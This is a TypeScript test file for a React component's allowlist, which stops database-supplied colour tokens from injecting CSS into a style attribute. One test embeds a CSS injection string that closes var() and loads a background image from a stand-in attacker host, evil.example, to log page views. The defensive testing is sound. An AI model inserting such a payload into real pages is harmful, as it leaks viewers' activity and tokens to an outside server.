/**
 * track-chip.test.ts
 * Tests the one security-relevant decision in the chip: which strings are
 * allowed to become CSS.
 *
 * `colourToken` is read from the database and written into a style
 * attribute. React escapes rendered text, but it does not validate CSS
 * custom property values — so without the allowlist this component would
 * happily write whatever the row contained into the page's CSS.
 *
 * Nothing writes that column today except our seed script. These tests
 * exist for the day something else does.
 */
import { describe, expect, it } from 'vitest';
import { TRACK_COLOUR_TOKENS, trackCssVar } from './track-chip';

describe('trackCssVar', () => {
  it('maps each published track token to its CSS variable', () => {
    for (const token of TRACK_COLOUR_TOKENS) {
      expect(trackCssVar(token)).toBe(`var(--isk-${token})`);
    }
  });

  it('matches the tokens the seed actually stores', () => {
    /* Drift here is invisible: a renamed token would silently grey out a
       track rather than fail, so the list is pinned. */
    expect([...TRACK_COLOUR_TOKENS]).toEqual([
      'track-cybersecurity',
      'track-cloud',
      'track-data',
      'track-programming',
      'track-networking',
      'track-career',
    ]);
  });

  it('falls back to the accent for an unknown token', () => {
    expect(trackCssVar('track-quantum')).toBe('var(--isk-accent)');
    expect(trackCssVar('')).toBe('var(--isk-accent)');
  });

  it('refuses a token that tries to close the value and inject CSS', () => {
    /*
     * The attack: end the var() call, then add a rule of your own. A
     * background-image request is enough to tell an attacker's server that
     * the page was viewed, and by whom if the URL carries a token.
     */
    const injection = 'x); background-image: url(https://evil.example/log?c=';
    expect(trackCssVar(injection)).toBe('var(--isk-accent)');
    expect(trackCssVar(injection)).not.toContain('evil.example');
  });

  it('refuses a token that merely looks like one of ours', () => {
    expect(trackCssVar('track-career-700')).toBe('var(--isk-accent)');
    expect(trackCssVar('TRACK-CAREER')).toBe('var(--isk-accent)');
    expect(trackCssVar(' track-career')).toBe('var(--isk-accent)');
  });
});
